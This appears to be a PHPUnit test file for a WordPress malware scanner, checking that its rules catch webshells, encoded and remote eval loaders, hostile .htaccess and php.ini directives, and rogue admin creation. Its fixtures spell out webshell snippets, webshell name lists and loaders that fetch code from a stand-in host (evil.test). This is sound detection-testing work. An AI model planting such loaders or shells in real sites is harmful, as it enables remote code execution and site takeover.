<?php

declare(strict_types=1);

namespace ShieldX\Tests;

use PHPUnit\Framework\TestCase;
use ShieldX\Scanner\LocalScanner;
use ShieldX\Scanner\ScanRepository;
use ShieldX\Scanner\ScanRuleEngine;
use ShieldX\Storage\FileStorage;

final class ScanRuleEngineTest extends TestCase
{
    public function testReviewedHeuristicRequiresExactPathRuleAndCompleteBytes(): void
    {
        $engine = new ScanRuleEngine();
        $file = ['path' => 'wp-content/mu-plugins/reviewed.php'];
        $body = '<?php $json = file_get_contents("php://input");';
        $rule = 'SX-SCAN-PERSISTENCE-001';
        define('SHIELDX_REVIEWED_HEURISTICS', [$file['path'] => [$rule => hash('sha256', $body)]]);
        self::assertSame([], $engine->evaluateFile($file + ['contents' => $body]));
        self::assertContains($rule, array_column($engine->evaluateFile(['path' => 'wp-content/mu-plugins/different.php', 'contents' => $body]), 'rule_id'));
        self::assertContains($rule, array_column($engine->evaluateFile($file + ['contents' => $body . ' ']), 'rule_id'));
        self::assertContains($rule, array_column($engine->evaluateFile($file + ['contents' => $body, 'stream_window' => true]), 'rule_id'));
    }

    public function testInertUploadIndexMustMatchTheEntireFile(): void
    {
        $engine = new ScanRuleEngine();
        $file = ['path' => 'wp-content/uploads/logs/index.php'];
        foreach (['<?php', "<?php\n// Silence is golden.\n"] as $stub) {
            self::assertSame([], $engine->evaluateFile($file + ['contents' => $stub]));
            self::assertContains('SX-SCAN-UPLOAD-001', array_column($engine->evaluateFile($file + ['contents' => $stub . "\nreturn;"]), 'rule_id'));
        }
    }

    public function testPhpDocumentationAndServiceNamesAreNotShellOperators(): void
    {
        $engine = new ScanRuleEngine();
        $code = '<?php class FilesManager { function getFilesManagerService() {} }' . "\n"
            . '/** Read `$value` here. */ $key = $_POST; $sql = "SELECT `$column`";';
        $file = ['path' => 'wp-content/plugins/example/service.php'];
        self::assertSame([], $engine->evaluateFile($file + ['contents' => $code]));
        self::assertContains('SX-SCAN-MALWARE-014', array_column($engine->evaluateFile($file + ['contents' => $code . ' `$example`;']), 'rule_id'));
        self::assertContains('SX-SCAN-MALWARE-004', array_column($engine->evaluateFile($file + ['contents' => $code . ' class c99 {}']), 'rule_id'));
    }

    public function testSensitiveConfigBackupFileCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config.php.bak',
            'contents' => '',
        ]);

        self::assertCount(1, $issues);
        self::assertSame('SX-SCAN-CONFIG-001', $issues[0]['rule_id']);
        self::assertSame('critical', $issues[0]['severity']);
    }

    public function testExecutablePhpInUploadsCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/uploads/2026/06/cache.php',
            'contents' => '<?php echo "ok";',
        ]);

        self::assertContains('SX-SCAN-UPLOAD-001', array_column($issues, 'rule_id'));
    }

    public function testUploadExtensionEvasionCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/uploads/2026/06/photo.php.jpg',
            'contents' => '',
        ]);

        self::assertContains('SX-SCAN-UPLOAD-002', array_column($issues, 'rule_id'));
    }

    public function testSuspiciousHtaccessCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => '.htaccess',
            'contents' => 'AddHandler application/x-httpd-php .jpg',
        ]);

        self::assertContains('SX-SCAN-CONFIG-002', array_column($issues, 'rule_id'));
    }

    public function testWpConfigDynamicExecutionCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config.php',
            'contents' => '<?php eval(base64_decode($_POST["x"]));',
        ]);

        self::assertContains('SX-SCAN-CONFIG-003', array_column($issues, 'rule_id'));
    }

    public function testDockerWpConfigExtraHookCreatesCriticalIssue(): void
    {
        $contents = <<<'PHP'
<?php
if (!function_exists('getenv_docker')) {
    function getenv_docker($env, $default) {
        if ($fileEnv = getenv($env . '_FILE')) {
            return rtrim(file_get_contents($fileEnv), "\r\n");
        }
        else if (($val = getenv($env)) !== false) {
            return $val;
        }
        return $default;
    }
}

define( 'DB_NAME', getenv_docker('WORDPRESS_DB_NAME', 'wordpress') );

if ($configExtra = getenv_docker('WORDPRESS_CONFIG_EXTRA', '')) {
    eval($configExtra);
}
PHP;

        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config.php',
            'contents' => $contents,
        ]);

        self::assertContains('SX-SCAN-CONFIG-003', array_column($issues, 'rule_id'));
    }

    public function testKnownGoodWordfenceHtaccessAutoPrependDoesNotCreateIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => '.htaccess',
            'contents' => <<<'HTACCESS'
# Wordfence WAF
<IfModule mod_php7.c>
php_value auto_prepend_file '/var/www/html/wordfence-waf.php'
</IfModule>
# END Wordfence WAF
HTACCESS,
        ]);

        self::assertNotContains('SX-SCAN-CONFIG-002', array_column($issues, 'rule_id'));
    }

    public function testDockerWpConfigWithSaltCommentDoesNotCreateRemoteLoaderIssue(): void
    {
        $contents = <<<'PHP'
<?php
// See https://api.wordpress.org/secret-key/1.1/salt/ when generating salts.
if ($fileEnv = getenv('WORDPRESS_DB_PASSWORD_FILE')) {
    $password = rtrim(file_get_contents($fileEnv), "\r\n");
}
require_once ABSPATH . 'wp-settings.php';
PHP;

        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-config-docker.php',
            'contents' => $contents,
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-010', array_column($issues, 'rule_id'));
    }

    public function testUnexpectedAdminAssetPhpCreatesIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-admin/images/logo.php',
            'contents' => '<?php echo "ok";',
        ]);

        self::assertContains('SX-SCAN-CORE-002', array_column($issues, 'rule_id'));
    }

    public function testEncodedDynamicExecutionCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/includes/helper.php',
            'contents' => '<?php eval(base64_decode($_POST["payload"]));',
        ]);

        self::assertContains('SX-SCAN-MALWARE-001', array_column($issues, 'rule_id'));
    }

    public function testRequestDrivenCommandExecutionCreatesHighIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/themes/site/functions.php',
            'contents' => '<?php $cmd = $_GET["cmd"]; system($cmd);',
        ]);

        self::assertContains('SX-SCAN-MALWARE-002', array_column($issues, 'rule_id'));
    }

    public function testJavaScriptRequestAndExecWordsDoNotCreatePhpCommandIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-includes/js/plupload/wp-plupload.js',
            'contents' => 'var request = window.$_GET || {}; queue.exec();',
        ]);

        self::assertNotContains('SX-SCAN-MALWARE-002', array_column($issues, 'rule_id'));
    }

    public function testObfuscatedPhpCreatesMediumIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/loader.php',
            'contents' => "<?php preg_replace('/.*/e', \$_POST['x'], 'x');",
        ]);

        self::assertContains('SX-SCAN-MALWARE-003', array_column($issues, 'rule_id'));
    }

    public function testWebshellRuleScansShieldXSourceWithoutSelfMatches(): void
    {
        $engine = new ScanRuleEngine();
        foreach (['Admin/AdminPage.php', 'Scanner/ScanRuleEngine.php'] as $relative) {
            $path = dirname(__DIR__, 2) . '/src/plugin/includes/' . $relative;
            $file = ['path' => 'wp-content/plugins/example/' . basename($path), 'content_stream_path' => $path];
            $result = $engine->evaluateFileStreamProgress($file);
            self::assertTrue($result['complete']);
            self::assertNotContains('SX-SCAN-MALWARE-004', array_column($result['issues'], 'rule_id'), $relative);
        }
    }

    public function testWebshellIndicatorsRemainActiveAlongsideRowSourceMethods(): void
    {
        $engine = new ScanRuleEngine();
        $file = ['path' => 'wp-content/plugins/xerotact-shield-x-security/includes/Scanner/ScanRuleEngine.php'];
        $body = '<?php function wafAccessRowSourceType(array $row) {}';
        $rule = 'SX-SCAN-MALWARE-004';
        self::assertNotContains($rule, array_column($engine->evaluateFile($file + ['contents' => $body]), 'rule_id'));
        foreach (['class WSO {}', 'function myWsoPanel() {}', 'class RowSourceWSO {}', 'class c99 {}',
            'mass deface', 'safe_mode bypass', 'PHP shell', 'command shell'] as $marker) {
            $issues = $engine->evaluateFile($file + ['contents' => $body . ' ' . $marker]);
            self::assertContains($rule, array_column($issues, 'rule_id'), $marker);
        }
    }

    /** @return array<int,string> */
    private function rulesFor(string $path, string $contents, array $extra = []): array
    {
        return array_column((new ScanRuleEngine())->evaluateFile(['path' => $path, 'contents' => $contents] + $extra), 'rule_id');
    }

    public function testIssue1236HarmlessNamesAreNotWebshellsButRealShellNamesStillAre(): void
    {
        $rule = 'SX-SCAN-MALWARE-004';
        $path = 'wp-content/plugins/example/names.php';
        foreach (['class getNewsOptionsHelper {}', 'class showReviewsOverviewHelper {}', 'class followsOrderHelper {}',
            'class FileManagerHelper {}', 'function FileManager($a) { return $a; }', 'function newsource() {}',
            'class ComposerAutoloaderInit5e0ac99bf3a4b5c6d7e8f90a1b2c3d4e { private static $loader; }',
            'class ComposerStaticInit5e0ar57bf3a4b5c6d7e8f90a1b2c3d4e {}',
            'class FileManager { function save() { if (!defined("ABSPATH")) exit; check_admin_referer("x"); file_put_contents($this->p, $_POST["v"]); } }'] as $code) {
            self::assertNotContains($rule, $this->rulesFor($path, '<?php ' . $code), $code);
        }
        foreach (['class WSO {}', 'function wsoEx($in) {}', 'function wso_login() {}', 'function WSOsetcookie($k) {}', 'function wsologin() {}',
            'function myWsoPanel() {}', 'function my_wso() {}', 'function c99sh_exec($c) {}', 'function c99shexit() {}', 'function myC99shell() {}',
            'function r57shell() {}', 'class b374k {}', 'class IndoXploit {}', 'class FilesMan {}', 'function actionFilesMan() {}',
            'function alfacgiapi() {}', 'class MiniShell {}',
            'function mywsopanel() { system($c); }',
            'class FileManager { function run() { exec($_POST["c"]); } }',
            'class FileManager { function save() { file_put_contents($_POST["p"], $_POST["v"]); } }'] as $code) {
            self::assertContains($rule, $this->rulesFor($path, '<?php ' . $code), $code);
        }
    }

    public function testIssue1232EvaluatedLoadersAreFoundBehindTextBracketsAndVariables(): void
    {
        $path = 'wp-content/themes/shop/cache.php';
        $url = "'https://evil.test/shell.txt'";
        foreach ([
            "eval('?>' . base64_decode('ZWNobyAxOw=='));",
            'eval("?>" . gzinflate(base64_decode($p)));',
            "eval(@base64_decode('ZWNobyAxOw=='));",
            "eval((base64_decode('ZWNobyAxOw==')));",
            "@eval( ( @gzuncompress( \$x ) ) );",
            "assert('' . str_rot13('cucvasb();'));",
            "\$c = base64_decode('ZWNobyAxOw=='); eval(\$c);",
            "\$c = @base64_decode('ZWNobyAxOw=='); \$d = trim(\$c); eval('?>' . \$d);",
        ] as $code) {
            self::assertContains('SX-SCAN-MALWARE-001', $this->rulesFor($path, '<?php ' . $code), $code);
        }
        foreach ([
            "eval('?>' . file_get_contents($url));",
            "eval(@file_get_contents($url));",
            "\$c = file_get_contents($url); eval('?>' . \$c);",
            "\$u = $url; \$c = @file_get_contents(\$u); eval('?>' . \$c);",
            "\$h = curl_init($url); \$c = curl_exec(\$h); eval('?>' . \$c);",
            "\$r = wp_remote_get($url); \$c = wp_remote_retrieve_body(\$r); eval(\$c);",
            "eval('?>' . wp_remote_retrieve_body(wp_remote_get($url)));",
        ] as $code) {
            self::assertContains('SX-SCAN-MALWARE-010', $this->rulesFor($path, '<?php ' . $code), $code);
        }
        foreach ([
            '// See https://example.test/docs' . "\n" . '$c = file_get_contents($file); eval("?>" . $c);',
            '// See https://example.test/docs' . "\n" . 'eval("?>" . file_get_contents($template));',
            '$icon = base64_decode($svg); echo $icon; $code = $compiler->compile($template); eval("?>" . $code);',
            '$c = base64_decode($icon); $c = "return 1;"; eval($c);',
            '$body = wp_remote_get("https://example.test/feed"); echo $body["body"];',
        ] as $code) {
            $rules = $this->rulesFor($path, '<?php ' . $code);
            self::assertNotContains('SX-SCAN-MALWARE-001', $rules, $code);
            self::assertNotContains('SX-SCAN-MALWARE-010', $rules, $code);
        }
    }

    public function testIssue1232LoaderPatternsStayFastOnLargeInput(): void
    {
        $unit = '$a=base64_decode($b);eval(((((((((((@@@@"x"."y".';
        foreach ([str_repeat($unit, 5000), str_repeat('$a=base64_decode(', 15000), str_repeat("eval('", 40000),
            'eval(' . str_repeat('(@ ', 80000), str_repeat('$v=$v.$v;eval($v', 15000)] as $index => $body) {
            $started = microtime(true);
            (new ScanRuleEngine())->evaluateFile(['path' => 'wp-content/themes/shop/big.php', 'contents' => '<?php ' . $body]);
            self::assertLessThan(3.0, microtime(true) - $started, 'sample ' . $index);
            self::assertSame(PREG_NO_ERROR, preg_last_error());
        }
        $path = tempnam(sys_get_temp_dir(), 'sx-eval-');
        try {
            file_put_contents($path, '<?php ' . str_repeat('$ok = trim($value);' . "\n", 60000) . "eval('?>' . base64_decode('ZWNobyAxOw=='));");
            $issues = (new ScanRuleEngine())->evaluateFileStream(['path' => 'wp-content/themes/shop/big.php', 'content_stream_path' => $path]);
            self::assertContains('SX-SCAN-MALWARE-001', array_column($issues, 'rule_id'));
        } finally {
            unlink($path);
        }
    }

    public function testIssue1232IndentedLoadersAreFoundAndAssertionsAreNot(): void
    {
        $path = 'wp-content/themes/shop/cache.php';
        foreach ([' ', str_repeat(' ', 9), "\n        ", "\n" . str_repeat(' ', 40), "\r\n\t\t\t\t\t\t\t\t\t\t"] as $space) {
            foreach (["eval({$space}base64_decode('ZWNobyAxOw==')\n);", "\$c ={$space}base64_decode('ZWNobyAxOw==');\neval({$space}'?>'{$space}.{$space}\$c\n);",
                "eval({$space}@{$space}({$space}gzinflate(\$x)));"] as $code) {
                self::assertContains('SX-SCAN-MALWARE-001', $this->rulesFor($path, '<?php ' . $code), json_encode($code));
            }
        }
        foreach (["\$o = base64_decode('eA=='); assert(\$o);", "\$o = base64_decode('eA=='); assert(\$o . ';');", "\$o = base64_decode('eA=='); assert(\$o, 'x');"] as $code) {
            self::assertContains('SX-SCAN-MALWARE-001', $this->rulesFor($path, '<?php ' . $code), $code);
        }
        foreach (['$o = base64_decode($x); assert($o !== false);', '$k = hex2bin($h); \assert($k !== false);', '$o = base64_decode($x); assert($o instanceof Y);',
            '$r = curl_exec($c); assert($r !== false);', '$o = base64_decode($x); assert(is_string($o));'] as $code) {
            self::assertSame([], $this->rulesFor($path, '<?php ' . $code), $code);
        }
    }

    public function testIssue1232PaddingCannotUseUpTheTimeForLaterRules(): void
    {
        $engine = new ScanRuleEngine();
        $method = new \ReflectionMethod($engine, 'evaluatedVariables');
        if (PHP_VERSION_ID < 80100) {
            $method->setAccessible(true);
        }
        $padding = '/*base64_decode( ' . str_repeat('eval($a);$a=1;', 5000) . str_repeat('eval($a);', 9000) . '*/';
        $started = microtime(true);
        self::assertSame([], $method->invoke($engine, '<?php ' . $padding));
        // The slow form needed over 0.2 seconds, more than the whole budget of one file.
        self::assertLessThan(0.1, microtime(true) - $started);
        $code = "\nfunction wsoHeader(){} include('http://evil.test/a.txt'); if(isset(\$_GET[\"cmd\"])){system(\$_GET[\"cmd\"]);}";
        foreach ([$padding, '/*preg_replace(/' . str_repeat('e', 40000) . '*/'] as $index => $text) {
            $rules = $this->rulesFor('wp-content/themes/shop/a.php', '<?php ' . $text . $code);
            self::assertSame([], array_diff($this->rulesFor('wp-content/themes/shop/a.php', '<?php ' . $code), $rules), 'padding ' . $index);
        }
        self::assertContains('SX-SCAN-MALWARE-003', $this->rulesFor('wp-content/themes/shop/a.php', '<?php preg_replace("/.*/e", $x, "");'));
    }

    public function testIssue1236FileManagerShellsWithOtherOperationsAreStillFound(): void
    {
        $rule = 'SX-SCAN-MALWARE-004';
        $path = 'wp-content/themes/shop/fm.php';
        foreach (['copy($_FILES["f"]["tmp_name"], $_POST["d"]);', 'readfile($_GET["f"]);', 'system(file_get_contents("php://input"));', 'system($_SERVER["HTTP_X"]);',
            '$p = $_POST["p"]; include $p;', 'rmdir($_GET["d"]);', '$d = $_GET["d"]; scandir($d);', 'echo file_get_contents($_GET["f"]);', 'exec(filter_input(INPUT_GET, "c"));',
            '$_GET["f"]($_GET["x"]);', 'pcntl_exec($_GET["f"]);', 'system($GLOBALS["_POST"]["c"]);'] as $code) {
            self::assertContains($rule, $this->rulesFor($path, '<?php class FileManager {} ' . $code), $code);
        }
        foreach (['defined("ABSPATH") || exit; class X_FileManager { function a() { copy($_FILES["f"]["tmp_name"], "x"); } }',
            'class FileManager { function a() { copy($this->a, $this->b); include $this->t; } }',
            'class FileManager { function a() { return file_get_contents($this->a) . $_GET["page"]; } }'] as $code) {
            self::assertNotContains($rule, $this->rulesFor($path, '<?php ' . $code), $code);
        }
    }

    public function testIssue1237TextThatApacheIgnoresCannotExcuseARealDirective(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        $path = 'wp-content/uploads/.htaccess';
        $set = 'SetHandler application/x-httpd-php';
        $block = '<FilesMatch "\.php$">';
        $host = 'RewriteCond %{HTTP_HOST} ^www\.(.*)$ [NC]';
        $query = 'RewriteCond %{QUERY_STRING} u=(.*)';
        $redirect = 'RewriteRule .* https://%1/ [R]';
        foreach (["# $block\n$set", " \t# $block\r\n$set", "<FilesMatch \"\\.jpg$\">\n# $block\n$set\n</FilesMatch>", "SetEnv X '$block'\n$set", "SetEnv X \\\n'$block'\n$set",
            "Set\\\nHandler application/x-httpd-php", str_repeat("\n", 200000) . "# $block\n$set", str_repeat("SetEnv X '$block'\n", 20000) . $set,
            "$query\n# $host\n$redirect", "$query\nSetEnv A \"$host\"\n$redirect", "$query [NC,OR]\n$host\n$redirect"] as $text) {
            $started = microtime(true);
            self::assertContains($rule, $this->rulesFor($path, $text . "\n"), substr($text, 0, 120));
            self::assertLessThan(1.0, microtime(true) - $started);
        }
        self::assertNotContains($rule, $this->rulesFor('.htaccess', "$block\n# note\n  $set\n</FilesMatch>\n"));
        foreach (["# $set", "$host\n$redirect", "RewriteCond %{HTTPS} off [OR]\n$host\n$redirect", "# RewriteRule ^ https://evil.test/ [R]"] as $text) {
            self::assertNotContains($rule, $this->rulesFor($path, $text . "\n"), $text);
        }
    }

    public function testIssue1237HiddenSeparatorsAndEmptyAlternativesDoNotHideAMapping(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        $set = "SetHandler application/x-httpd-php\n</FilesMatch>\n";
        foreach (["AddType application/x-httpd-php .php\r.jpg\n", "AddHandler application/x-httpd-php .php\r.jpg\n", "AddHandler application/x-httpd-php\r.jpg\n",
            "<FilesMatch \"\\.(php|)$\">\n$set", "<FilesMatch \"\\.(php||phtml)$\">\n$set", "<FilesMatch \"\\.(|php)$\">\n$set", "<FilesMatch \"\\.php|$\">\n$set"] as $text) {
            self::assertContains($rule, $this->rulesFor('.htaccess', $text), json_encode($text));
        }
        foreach (["AddType application/x-httpd-php .php .phtml\r\n", "AddHandler application/x-httpd-php81 .php\r\n", "<FilesMatch \"\\.(php4|php5|php7|php|phtml)$\">\r\n$set",
            "<FilesMatch \"\\.(php[3-7]?|phtml)$\">\n$set", "<FilesMatch \"\\.php$\">\n$set"] as $text) {
            self::assertNotContains($rule, $this->rulesFor('.htaccess', $text), json_encode($text));
        }
    }

    public function testIssue1237HtaccessThatTurnsPhpOnInsideUploadsIsReported(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        foreach (["<FilesMatch \"\\.php$\">\n  SetHandler application/x-httpd-php\n</FilesMatch>\n", "AddHandler application/x-httpd-php .php\n", "addtype 'application/x-httpd-php82' .php\n"] as $text) {
            self::assertContains($rule, $this->rulesFor('wp-content/uploads/.htaccess', $text), $text);
            self::assertContains($rule, $this->rulesFor('wp-content/uploads/2024/.htaccess', $text), $text);
            self::assertNotContains($rule, $this->rulesFor('.htaccess', $text), $text);
        }
        // SHIELD-X writes its own rules there.
        foreach ([[\ShieldX\Security\Lockdown::class, 'noExecHtaccessBody'], [\ShieldX\Security\Hardening::class, 'noExecHtaccessBody'], [\ShieldX\Security\Hardening::class, 'sandboxNoExecHtaccessBody']] as [$class, $name]) {
            $method = new \ReflectionMethod($class, $name);
            if (PHP_VERSION_ID < 80100) {
                $method->setAccessible(true);
            }
            $body = $method->invoke($method->isStatic() ? null : (new \ReflectionClass($class))->newInstanceWithoutConstructor());
            self::assertStringContainsString('RemoveHandler', $body);
            self::assertNotContains($rule, $this->rulesFor('wp-content/uploads/.htaccess', $body . "\n# AddHandler application/x-httpd-php .php\n"), $class);
        }
    }

    public function testIssue1233BareWordsThatTurnPrependOffAreNormal(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        foreach (['.user.ini', 'php.ini'] as $path) {
            foreach (['Off', 'No', 'false', 'null', 'NONE', 'off ; c', "off\r"] as $value) {
                self::assertNotContains($rule, $this->rulesFor($path, "auto_prepend_file = $value\n"), json_encode($value));
            }
            foreach (['"off"', "'no'", 'On', 'yes', '/tmp/off', 'off.php', 'off"/tmp/x.php"', "off\rauto_append_file = /tmp/x.php"] as $value) {
                self::assertContains($rule, $this->rulesFor($path, "auto_prepend_file = $value\n"), json_encode($value));
            }
        }
    }

    public function testIssue1236FileManagerShellsThatUseFputsOrListFoldersAreFound(): void
    {
        $rule = 'SX-SCAN-MALWARE-004';
        $path = 'wp-content/plugins/zz/inc/a.php';
        $list = ['$h = fopen($p = $_POST["p"], "w"); fputs($h, $_POST["c"]);', 'foreach (glob($_GET["d"] . "/*") as $f) { echo $f; }', '$d = $_GET["d"]; print_r(glob("$d/*"));',
            'foreach (new DirectoryIterator($_GET["d"]) as $f) { echo $f; }', 'foreach (new RecursiveDirectoryIterator($_GET["d"]) as $f) { echo $f; }',
            'foreach (new \\FilesystemIterator($_GET["d"]) as $f) { echo $f; }', 'foreach (new GlobIterator($_GET["d"]) as $f) { echo $f; }'];
        foreach ($list as $code) {
            self::assertContains($rule, $this->rulesFor($path, '<?php function filemanager() { ' . $code . ' }'), $code);
            foreach (['defined("ABSPATH") || exit; ', 'current_user_can("manage_options") || exit; '] as $guard) {
                self::assertNotContains($rule, $this->rulesFor($path, '<?php ' . $guard . 'function filemanager() { ' . $code . ' }'), $code);
            }
        }
        self::assertNotContains($rule, $this->rulesFor($path, '<?php class FileManager { function a() { fputs($this->h, "x"); return glob($this->d . "/*"); } }'));
    }

    public function testIssue1233PhpIniSpellingsThatPhpAcceptsAreReported(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        $root = rtrim(str_replace('\\', '/', (string) ABSPATH), '/');
        $extra = ['absolute_path' => $root . '/.user.ini'];
        foreach (['auto_prepend_file=""/tmp/evil.php', 'auto_prepend_file="none"', "; hi\rauto_prepend_file=/tmp/evil.php", "auto_prepend_file = '$root/wordfence-waf.php'.bak",
            '[x] auto_prepend_file=/tmp/evil.php', "\xEF\xBB\xBFauto_prepend_file=/tmp/evil.php"] as $line) {
            self::assertContains($rule, $this->rulesFor('.user.ini', $line . "\n", $extra), json_encode($line));
        }
        foreach (['auto_prepend_file = none ; x', 'auto_prepend_file=', 'auto_prepend_file="" ; off', "; Wordfence\r\nauto_prepend_file = '$root/wordfence-waf.php'\r\n; END",
            "auto_prepend_file = \"$root/wordfence-waf.php\" ; x"] as $line) {
            self::assertNotContains($rule, $this->rulesFor('.user.ini', $line . "\n", $extra), json_encode($line));
        }
    }

    public function testIssue1233PhpIniPrependIsReportedExceptForKnownLoaders(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        $root = rtrim(str_replace('\\', '/', (string) ABSPATH), '/');
        $at = static function (string $path) use ($root): array {
            return ['absolute_path' => $root . '/' . $path];
        };
        foreach (['.user.ini', 'php.ini', 'wp-content/uploads/.user.ini'] as $path) {
            foreach (['auto_prepend_file = "/home/u/public_html/wp-content/uploads/.cache.ico"', "AUTO_APPEND_FILE=/tmp/x.php",
                'auto_prepend_file = ' . $root . '/wp-content/uploads/wordfence-waf.php',
                "auto_prepend_file = '$root/wordfence-waf.php.txt'",
                "memory_limit = 256M\r\n  auto_prepend_file = \"/tmp/evil.php\" ; Wordfence\r\n"] as $line) {
                self::assertContains($rule, $this->rulesFor($path, $line, $at($path)), $path . ' ' . $line);
            }
            foreach (['; auto_prepend_file = "/tmp/x.php"', 'auto_prepend_file =', 'auto_prepend_file = none', 'auto_prepend_file = ""',
                "; Wordfence WAF\nauto_prepend_file = '$root/wordfence-waf.php'\n; END Wordfence WAF", 'memory_limit = 256M'] as $line) {
                self::assertNotContains($rule, $this->rulesFor($path, $line, $at($path)), $path . ' ' . $line);
            }
        }
        self::assertContains($rule, $this->rulesFor('.htaccess', "php_value auto_prepend_file '$root/wp-content/uploads/wordfence-waf.php'", $at('.htaccess')));
        self::assertNotContains($rule, $this->rulesFor('.htaccess', "php_value auto_prepend_file '$root/wordfence-waf.php'", $at('.htaccess')));
    }

    /**
     * @runInSeparateProcess
     * @preserveGlobalState disabled
     */
    public function testIssue1233RecoveryPrependIsAllowedOnlyAtItsConfiguredPath(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        $block = "; BEGIN SHIELD-X Recovery auto_prepend_file\nauto_prepend_file = \"%s\"\n; END SHIELD-X Recovery auto_prepend_file\n";
        self::assertContains($rule, $this->rulesFor('.user.ini', sprintf($block, '/srv/vault/early-waf.php')));
        eval('namespace ShieldXRecovery; class RecoveryInstaller { public static function defaultVaultDir(string $root): string { return "/srv/vault"; } }');
        self::assertNotContains($rule, $this->rulesFor('.user.ini', sprintf($block, '/srv/vault/early-waf.php')));
        self::assertContains($rule, $this->rulesFor('.user.ini', sprintf($block, '/srv/other/early-waf.php')));
        self::assertContains($rule, $this->rulesFor('.user.ini', sprintf($block, '/srv/vault/../x/early-waf.php')));
        $htaccess = "# BEGIN SHIELD-X Recovery auto_prepend_file\nphp_value auto_prepend_file \"%s\"\n# END SHIELD-X Recovery auto_prepend_file\n";
        self::assertNotContains($rule, $this->rulesFor('.htaccess', sprintf($htaccess, '/srv/vault/early-waf.php')));
        self::assertContains($rule, $this->rulesFor('.htaccess', sprintf($htaccess, '/tmp/early-waf.php')));
    }

    public function testIssue1237OwnRedirectsAndPhpHandlersAreNormalButForeignOnesAreNot(): void
    {
        $rule = 'SX-SCAN-CONFIG-002';
        foreach ([
            "RewriteCond %{HTTPS} !=on\nRewriteRule ^(.*)$ https://%{HTTP_HOST}/$1 [R=301,L]",
            'RewriteRule ^(.*)$ https://%{SERVER_NAME}%{REQUEST_URI} [R=301,L]',
            'RewriteRule ^(.*)$ https://www.%{HTTP_HOST}/$1 [R=301,L]',
            'RewriteRule ^(.*)$ "https://www.example.test/$1" [R=301,L]',
            "RewriteCond %{HTTP_HOST} ^www\\.(.+)$ [NC]\nRewriteRule ^ https://%1%{REQUEST_URI} [R=301,L]",
            "<IfModule mime_module>\n  AddHandler application/x-httpd-php81 .php .php8 .phtml\n</IfModule>",
            "<FilesMatch \"\\.(php4|php5|php|phtml)$\">\nSetHandler application/x-httpd-php74\n</FilesMatch>",
        ] as $text) {
            self::assertNotContains($rule, $this->rulesFor('.htaccess', $text), $text);
        }
        foreach ([
            'RewriteRule ^(.*)$ https://evil.test/$1 [R=302,L]',
            'RewriteRule ^(.*)$ https://%{HTTP_HOST}.evil.test/$1 [L]',
            'RewriteRule ^(.*)$ https://%{HTTP_HOST}@evil.test/$1 [L]',
            'RewriteRule ^(.*)$ https://example.test.evil.test/$1 [L]',
            "RewriteRule ^a$ https://%{HTTP_HOST}/a [L]\nRewriteRule ^b$ http://evil.test/b [L]",
            "RewriteCond %{QUERY_STRING} ^u=(.+)$\nRewriteRule ^ https://%1/ [R,L]",
            'AddHandler application/x-httpd-php .jpg',
            'AddHandler application/x-httpd-php81 .php .ico',
            "AddType application/x-httpd-php .php \\\n .png",
            'SetHandler application/x-httpd-php',
            "<FilesMatch \"\\.(php|gif)$\">\nSetHandler application/x-httpd-php\n</FilesMatch>",
            "<FilesMatch \"\\.php$\">\n</FilesMatch>\nSetHandler application/x-httpd-php",
        ] as $text) {
            self::assertContains($rule, $this->rulesFor('.htaccess', $text), $text);
        }
    }

    public function testWebshellIndicatorCreatesCriticalIssue(): void
    {
        $issues = (new ScanRuleEngine())->evaluateFile([
            'path' => 'wp-content/plugins/example/c99.php',
            'contents' => '<?php if (isset($_REQUEST["cmd"])) { system($_REQUEST["cmd"]); }',
        ]);

        self::assertContains('SX-SCAN-MALWARE-004', array_column($issues, 'rule_id'));
    }

    public function testRequestAndExecutionIndicatorsAreCorrelatedAcrossResumes(): void
    {
        $path = tempnam(sys_get_temp_dir(), 'sx-stream-');
        try {
            file_put_contents($path, '$' . '_POST' . str_repeat(' ', 300000) . 'ev' . 'al(');
            $engine = new ScanRuleEngine();
            $file = ['path' => 'wp-content/themes/example/functions.php', 'content_stream_path' => $path];
            $first = $engine->evaluateFileStreamProgress($file, microtime(true) - 1);
            self::assertFalse($first['complete']);
            $file['scan_indicators'] = $first['scan_indicators'] ?? [];
            $last = $engine->evaluateFileStreamProgress($file, null, $first['next_offset']);
            self::assertContains('SX-SCAN-MALWARE-012', array_column($last['issues'], 'rule_id'));
        } finally {
            unlink($path);
        }
    }

    public static function additionalThemeIndicators(): array
    {
        $request = '$' . '_POST';
        return [
            'nested decoder' => ['001', 'ev' . 'al(gzuncompress(base64_decode('],
            'escaped callback' => ['018', '$fixture="\\146\\151\\170\\164"; array_map($fixture, ' . $request],
            'legacy three hex escapes' => ['018', '$fixture="' . '\x61\x62\x63' . '"; $fixture(' . $request],
            'joined role' => ['005', "wp_insert_" . "user(['role' => 'admin'.'istrator'"],
            'character role' => ['005', "wp_insert_" . "user(['role' => chr(97).'dministrator'"],
            'variable role' => ['005', 'set_' . 'role($role);' . $request],
        ];
    }

    /** @dataProvider additionalThemeIndicators */
